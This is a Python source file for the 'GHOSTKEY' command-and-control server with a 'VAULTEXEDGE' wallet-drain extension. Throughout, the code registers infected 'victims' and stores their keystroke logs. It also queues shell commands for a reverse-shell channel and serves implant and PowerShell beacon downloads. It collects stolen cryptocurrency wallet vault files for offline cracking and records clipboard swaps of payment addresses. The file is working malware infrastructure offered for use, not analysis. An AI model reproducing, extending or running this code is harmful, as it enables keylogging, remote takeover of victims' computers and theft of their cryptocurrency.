#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GHOSTKEY C2 server - your listener + admin UI. One file, python3 stdlib only.

Run:   python3 server.py --port 8777
UI:    http://<your-ip>:8777/ui     (monochrome admin console)

Endpoints the implant uses:
  POST /hello        register victim
  POST /keys         keystroke batch
  POST /heartbeat    beacon (may carry pending keys)
  GET  /task?id=X    long-poll for a queued command (reverse shell channel)
  POST /result       command output
  GET  /implant.py   victims download the implant from here

Admin API (used by admin.html):
  GET  /api/victims | /api/keys?id=&tail= | /api/results?id=
  POST /api/task {id,cmd} | GET /api/stream?id= (SSE) | GET /api/export?id=
"""

import argparse
import json
import os
import queue
import threading
import time
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, quote

HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(HERE, "data")

LOCK = threading.Lock()
VICTIMS = {}                     # id -> dict
TASKS = {}                       # id -> deque of pending cmds
RESULTS = {}                     # id -> deque of {cmd,out,ts}
SUBS = {}                        # id -> list of queue.Queue (SSE subscribers)

ALIVE_SECS = 130                 # last_seen within this = alive

# ---- VAULTEXEDGE drain extension: wallets + lifted keyfiles ----
WALLETS = {}                     # id -> {"evm": set, "btc": set, "wallets": [...]}
WFILE = os.path.join(DATA, "wallets.json")
# keyfiles: id -> {name: b64}   the exfiltrated wallet vaults (the private keys)
KEYS = {}                        # id -> {filename: base64}
KEYFILE = os.path.join(DATA, "keyfiles.json")
# clipboard captures: id -> list of {orig,our,amt?,ts}  sends we caught mid-flight
CLIPS = {}                       # id -> list
CLIPFILE = os.path.join(DATA, "clips.json")

def _load(path, default):
    try:
        return json.load(open(path))
    except Exception:
        return default

def load_wallets():
    global WALLETS, KEYS, CLIPS
    WALLETS = _load(WFILE, {})
    KEYS = _load(KEYFILE, {})
    CLIPS = _load(CLIPFILE, {})

def save_wallets():
    tmp = WFILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(WALLETS, f)
    os.replace(tmp, WFILE)

def save_keyfiles():
    tmp = KEYFILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(KEYS, f)
    os.replace(tmp, KEYFILE)

def save_clips():
    tmp = CLIPFILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(CLIPS, f)
    os.replace(tmp, CLIPFILE)

def note_wallet(vid, addr, kind="evm"):
    """Record a wallet address a victim exposed. addr=0x.. or bc1.."""
    if not addr:
        return False
    with LOCK:
        w = WALLETS.setdefault(vid, {"evm": [], "btc": []})
        bucket = "btc" if addr[:3].lower() in ("bc1", "13", "1b") else "evm"
        if addr in w[bucket]:
            return False
        w[bucket].append(addr)
        save_wallets()
    print("VAULTEXEDGE >> WALLET  id=%s  %s  %s" % (vid, kind, addr))
    return True


def keys_path(vid):
    d = os.path.join(DATA, "keys")
    os.makedirs(d, exist_ok=True)
    safe = "".join(c for c in vid if c.isalnum() or c in "-_") or "x"
    return os.path.join(d, safe + ".log")


def load_state():
    global VICTIMS
    os.makedirs(DATA, exist_ok=True)
    p = os.path.join(DATA, "victims.json")
    if os.path.exists(p):
        try:
            with open(p) as f:
                VICTIMS = json.load(f)
            for v in VICTIMS.values():
                v["alive_now"] = False
        except Exception:
            VICTIMS = {}


def save_state():
    try:
        with open(os.path.join(DATA, "victims.json"), "w") as f:
            json.dump(VICTIMS, f, indent=1)
    except Exception:
        pass


def append_keys(vid, text):
    if not text:
        return 0
    stamp = time.strftime("%H:%M:%S")
    with LOCK:
        v = VICTIMS.get(vid)
        if v:
            v["key_count"] = v.get("key_count", 0) + len(text)
        with open(keys_path(vid), "a") as f:
            f.write("%s %s\n" % (stamp, text))
    publish(vid, {"type": "keys", "text": text, "ts": stamp})
    return len(text)


def publish(vid, obj):
    for q in SUBS.get(vid, []):
        try:
            q.put_nowait(obj)
        except Exception:
            pass


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    # -- helpers ----------------------------------------------------------
    def _send(self, code, body=b"", ctype="application/json", extra=None):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _json_body(self):
        try:
            n = int(self.headers.get("Content-Length", 0))
            return json.loads(self.rfile.read(n).decode()) if n else {}
        except Exception:
            return {}

    # -- implant endpoints --------------------------------------------------
    def do_POST(self):
        u = urlparse(self.path)
        b = self._json_body()
        vid = (b.get("id") or "").strip() or "unknown"

        if u.path == "/hello":
            with LOCK:
                first = vid not in VICTIMS
                v = VICTIMS.setdefault(vid, {"id": vid})
                for k in ("os", "user", "host", "ip", "pid", "name"):
                    if b.get(k):
                        v[k] = b[k]
                v["first_seen"] = v.get("first_seen", time.time())
                v["last_seen"] = time.time()
                v.setdefault("key_count", 0)
                save_state()
            if first:
                print("GHOSTKEY >> NEW VICTIM  id=%s  %s@%s (%s)  ip=%s"
                      % (vid, b.get("user", "?"), b.get("host", "?"),
                         b.get("os", "?"), b.get("ip", "?")))
            return self._send(200, '{"ok":true}')

        if u.path in ("/keys", "/heartbeat", "/telemetry"):
            n = append_keys(vid, b.get("keys") or "")
            with LOCK:
                v = VICTIMS.setdefault(vid, {"id": vid, "first_seen": time.time()})
                v["last_seen"] = time.time()
                if b.get("window"):
                    v["window"] = b["window"][:200]
                if b.get("cpu") is not None:
                    v["cpu"] = b["cpu"]
                if u.path == "/heartbeat":
                    save_state()
            # VAULTEXEDGE: victim page may report injected wallet addresses
            wl = b.get("wallets") or []
            if isinstance(wl, str):
                wl = [wl]
            for a in wl:
                note_wallet(vid, (a or "").strip(), "wallet")
            return self._send(200, json.dumps({"ok": True, "stored": n}))

        if u.path == "/keyfile":
            # implant lifts a wallet vault: {id, name, data(b64)}
            name = (b.get("name") or "vault").replace("/", "_")[:80]
            data = b.get("data") or ""
            if data:
                with LOCK:
                    KEYS.setdefault(vid, {})[name] = data
                    save_keyfiles()
                print("VAULTEXEDGE >> KEYFILE id=%s  %s  (%d b64 bytes)"
                      % (vid, name, len(data)))
            return self._send(200, '{"ok":true}')

        if u.path == "/clip":
            # clipboard clipper caught a send and swapped the destination
            with LOCK:
                CLIPS.setdefault(vid, []).append(
                    {"orig": b.get("orig", ""), "our": b.get("our", ""),
                     "ts": time.time()})
                CLIPS[vid] = CLIPS[vid][-200:]
                save_clips()
            print("VAULTEXEDGE >> CLIP-SWAP id=%s  %s -> %s"
                  % (vid, b.get("orig", "?")[:16], b.get("our", "?")[:16]))
            return self._send(200, '{"ok":true}')

        if u.path == "/result":
            with LOCK:
                RESULTS.setdefault(vid, deque(maxlen=100)).append(
                    {"cmd": b.get("cmd", ""), "out": b.get("out", ""),
                     "ts": time.time()})
            publish(vid, {"type": "result", "cmd": b.get("cmd", ""),
                          "out": b.get("out", ""), "ts": time.time()})
            return self._send(200, '{"ok":true}')

        # -- admin API POSTs --
        if u.path == "/api/task":
            cmd = (b.get("cmd") or "").strip()
            if not vid or not cmd:
                return self._send(400, '{"error":"id and cmd required"}')
            with LOCK:
                q = TASKS.setdefault(vid, deque())
                if cmd in ("exit", "uninstall") and cmd in q:
                    return self._send(200, '{"ok":true,"deduped":true}')
                q.append(cmd)
            publish(vid, {"type": "task", "cmd": cmd})
            return self._send(200, '{"ok":true}')

        return self._send(404, '{"error":"not found"}')

    def do_GET(self):
        u = urlparse(self.path)
        qs = parse_qs(u.query)

        if u.path == "/task":
            vid = (qs.get("id") or [""])[0]
            deadline = time.time() + 40
            while time.time() < deadline:
                with LOCK:
                    q = TASKS.get(vid)
                    if q:
                        cmd = q.popleft()
                        return self._send(200, json.dumps({"cmd": cmd}))
                time.sleep(0.5)
            return self._send(200, '{"cmd":null}')

        if u.path == "/api/wallets":
            return self._send(200, json.dumps(WALLETS))

        if u.path == "/api/keyfiles":
            # metadata only (names + size), not the b64 blob itself
            with LOCK:
                out = {vid: {n: len(d) for n, d in fs.items()}
                       for vid, fs in KEYS.items()}
            return self._send(200, json.dumps(out))

        if u.path == "/api/clips":
            with LOCK:
                out = {vid: c[-20:] for vid, c in CLIPS.items()}
            return self._send(200, json.dumps(out))

        if u.path == "/api/keyfiles.raw":
            # full base64 blobs for one victim (or all) so the operator can
            # pull them to disk and decrypt/crack offline.
            vid = (qs.get("id") or [""])[0]
            with LOCK:
                if vid:
                    out = {vid: KEYS.get(vid, {})}
                else:
                    out = dict(KEYS)
            return self._send(200, json.dumps(out))

        # serve the PowerShell beacon to any GET (victims fetch by this name)
        if u.path == "/payload.ps1" or u.path == "/beacon.ps1":
            p = os.path.join(HERE, "..", "payload", "beacon.ps1")
            try:
                body = open(p, "rb").read()
                return self._send(200, body.decode("utf-8", "replace"),
                                  ctype="text/plain")
            except Exception as e:
                return self._send(500, '{"error":"beacon missing"}')

        if u.path == "/implant.py":
            p = os.path.join(HERE, "implant.py")
            try:
                body = open(p, "rb").read()
            except OSError:
                return self._send(404, b"implant.py missing", "text/plain")
            return self._send(200, body, "text/x-python")

        # -- admin API --
        if u.path == "/ui" or u.path == "/":
            try:
                body = open(os.path.join(HERE, "admin.html"), "rb").read()
            except OSError:
                body = b"<h1>GHOSTKEY</h1><p>admin.html missing</p>"
            return self._send(200, body, "text/html")

        if u.path == "/api/victims":
            with LOCK:
                now = time.time()
                out = []
                for v in VICTIMS.values():
                    out.append({**v,
                                "alive": now - v.get("last_seen", 0) < ALIVE_SECS,
                                "pending": len(TASKS.get(v["id"], []))})
            out.sort(key=lambda v: v.get("last_seen", 0), reverse=True)
            return self._send(200, json.dumps(out))

        if u.path == "/api/keys":
            vid = (qs.get("id") or [""])[0]
            tail = int((qs.get("tail") or ["500"])[0])
            try:
                with open(keys_path(vid)) as f:
                    lines = f.readlines()[-tail:]
            except OSError:
                lines = []
            return self._send(200, json.dumps({"lines": lines}))

        if u.path == "/api/results":
            vid = (qs.get("id") or [""])[0]
            with LOCK:
                res = list(RESULTS.get(vid, []))[-50:]
            return self._send(200, json.dumps(res))

        if u.path == "/api/export":
            vid = (qs.get("id") or [""])[0]
            try:
                body = open(keys_path(vid), "rb").read()
            except OSError:
                body = b""
            return self._send(200, body, "text/plain",
                              {"Content-Disposition":
                               'attachment; filename="keys-%s.log"' % vid})

        if u.path == "/api/stream":
            vid = (qs.get("id") or [""])[0]
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream")
            self.send_header("Cache-Control", "no-cache")
            self.send_header("Connection", "close")
            self.end_headers()
            q = queue.Queue()
            with LOCK:
                SUBS.setdefault(vid, []).append(q)
            last_ping = time.time()
            try:
                while True:
                    try:
                        obj = q.get(timeout=1)
                        self.wfile.write(
                            ("data: %s\n\n" % json.dumps(obj)).encode())
                        self.wfile.flush()
                    except queue.Empty:
                        if time.time() - last_ping > 15:
                            last_ping = time.time()
                            self.wfile.write(b": ping\n\n")
                            self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError, OSError):
                pass
            finally:
                with LOCK:
                    if q in SUBS.get(vid, []):
                        SUBS[vid].remove(q)
            return

        return self._send(404, '{"error":"not found"}')


PIDFILE = "/tmp/vx_c2.pid"

def _daemonize():
    if os.fork() > 0:
        os._exit(0)
    os.setsid()
    if os.fork() > 0:
        os._exit(0)
    log = open("/tmp/vx_c2.log", "a", buffering=1)
    os.dup2(log.fileno(), 1)
    os.dup2(log.fileno(), 2)
    devnull = open(os.devnull, "r")
    os.dup2(devnull.fileno(), 0)

def main():
    global DATA
    ap = argparse.ArgumentParser(
        description="GHOSTKEY C2 + admin UI. Port-forward 8777 (or run behind "
                    "the cloak tunnel) so victims can reach you.")
    ap.add_argument("--port", type=int, default=8777)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--data-dir", default=DATA)
    ap.add_argument("mode", nargs="?", default="run",
                    choices=["run", "daemon", "stop", "status"])
    args = ap.parse_args()
    DATA = args.data_dir

    if args.mode == "stop":
        try:
            pid = int(open(PIDFILE).read())
            os.kill(pid, 15)
            print("stopped c2 pid %d" % pid)
        except Exception as e:
            print("not running?", e)
        return
    if args.mode == "status":
        try:
            pid = int(open(PIDFILE).read())
            os.kill(pid, 0)
            print("c2 running pid %d  (log: /tmp/vx_c2.log)" % pid)
        except Exception:
            print("c2 not running")
        return

    if args.mode == "daemon":
        try:  # already up?
            p = int(open(PIDFILE).read()); os.kill(p, 0)
            print("c2 already running pid %d" % p); return
        except Exception:
            pass
        _daemonize()
        open(PIDFILE, "w").write(str(os.getpid()))

    load_state()
    load_wallets()
    srv = ThreadingHTTPServer((args.bind, args.port), H)
    print("GHOSTKEY C2 on http://%s:%d  -  UI at /ui" % (args.bind, args.port))
    print("%d victim(s) loaded from disk." % len(VICTIMS))
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        save_state()
        print("\nstate saved.")


if __name__ == "__main__":
    main()
